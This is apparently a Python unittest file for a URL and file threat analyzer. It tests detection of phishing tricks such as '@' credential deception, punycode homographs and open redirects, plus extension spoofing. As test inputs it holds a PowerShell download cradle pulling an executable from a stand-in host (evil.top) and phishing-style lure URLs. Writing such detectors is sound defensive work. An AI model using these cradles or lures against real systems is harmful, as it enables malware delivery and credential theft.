import unittest
from unittest.mock import patch

from backend.app.services.intelligence_engine import ThreatAnalyzer
from backend.app.services.osint_intelligence import LiveUrlIntel


class OsintAndDeepInspectionTests(unittest.TestCase):
    def setUp(self) -> None:
        self.analyzer = ThreatAnalyzer(enable_live_osint=False)

    def test_url_shortener_and_credential_at_deception_are_flagged(self) -> None:
        analysis = self.analyzer.analyze_url("https://google.com@bit.ly/verify-account")
        self.assertIn("Credential '@' deception in URL", analysis["reasons"])
        self.assertIn("URL shortener hides final destination", analysis["reasons"])
        self.assertIn("High-risk credential or wallet lure path", analysis["reasons"])
        self.assertGreaterEqual(analysis["score"], 70)
        self.assertIn(analysis["risk_level"], {"suspicious", "malicious"})
        report = analysis["intelligence_report"]
        self.assertLess(report["safe_probability"], 40)
        self.assertGreater(len(report["community_reviews"]["victim_risk_signals"]), 0)

    def test_punycode_homograph_and_open_redirect_are_detected(self) -> None:
        analysis = self.analyzer.analyze_url("https://xn--pypal-4ve.com/login?next=https://evil.top/steal")
        self.assertTrue(any("Punycode" in r for r in analysis["reasons"]))
        self.assertIn("Open redirect parameter detected", analysis["reasons"])
        self.assertNotEqual(analysis["risk_level"], "safe")

    def test_trusted_url_includes_provenance_and_high_safe_probability(self) -> None:
        analysis = self.analyzer.analyze_url("https://github.com/fastapi/fastapi")
        self.assertEqual(analysis["risk_level"], "safe")
        report = analysis["intelligence_report"]
        self.assertEqual(report["provenance"]["belongs_to"], "GitHub, Inc. (Microsoft)")
        self.assertGreaterEqual(report["safe_probability"], 90)
        self.assertEqual(report["community_reviews"]["consensus"], "Community & Reputation Safe")

    def test_urlhaus_listed_url_escalates_to_malicious(self) -> None:
        live_analyzer = ThreatAnalyzer(enable_live_osint=True)
        fake_intel = LiveUrlIntel(
            resolved_ips=["198.51.100.42"],
            dns_resolved=True,
            tls_valid=False,
            domain_age_days=4,
            urlhaus_status="listed",
            urlhaus_threat="malware_download",
            urlhaus_tags=["exe", "stealer"],
            feeds_checked=["DNS/IP", "TLS", "URLhaus (abuse.ch)"],
        )
        with patch("backend.app.services.intelligence_engine.gather_live_url_intel", return_value=fake_intel):
            analysis = live_analyzer.analyze_url("https://fresh-dropper-example.top/payload")
        self.assertEqual(analysis["risk_level"], "malicious")
        self.assertGreaterEqual(analysis["score"], 85)
        self.assertEqual(analysis["intelligence_report"]["community_reviews"]["consensus"], "High Victim Risk — Do Not Trust")

    def test_file_extension_spoofing_and_download_cradle_are_flagged(self) -> None:
        spoofed_pe = b"MZ\x90\x00" + b"powershell -Command Invoke-WebRequest https://evil.top/a.exe"
        analysis = self.analyzer.analyze_file("invoice_2026.pdf", spoofed_pe)
        self.assertIn("Extension spoofing detected (magic bytes mismatch)", analysis["reasons"])
        self.assertIn("Remote download cradle detected", analysis["reasons"])
        self.assertGreaterEqual(analysis["score"], 80)
        self.assertEqual(analysis["risk_level"], "malicious")
        report = analysis["intelligence_report"]
        self.assertEqual(report["provenance"]["detected_file_type"], "Windows PE Executable (EXE/DLL)")
        self.assertTrue(report["provenance"]["extension_spoofed"])


if __name__ == "__main__":
    unittest.main()
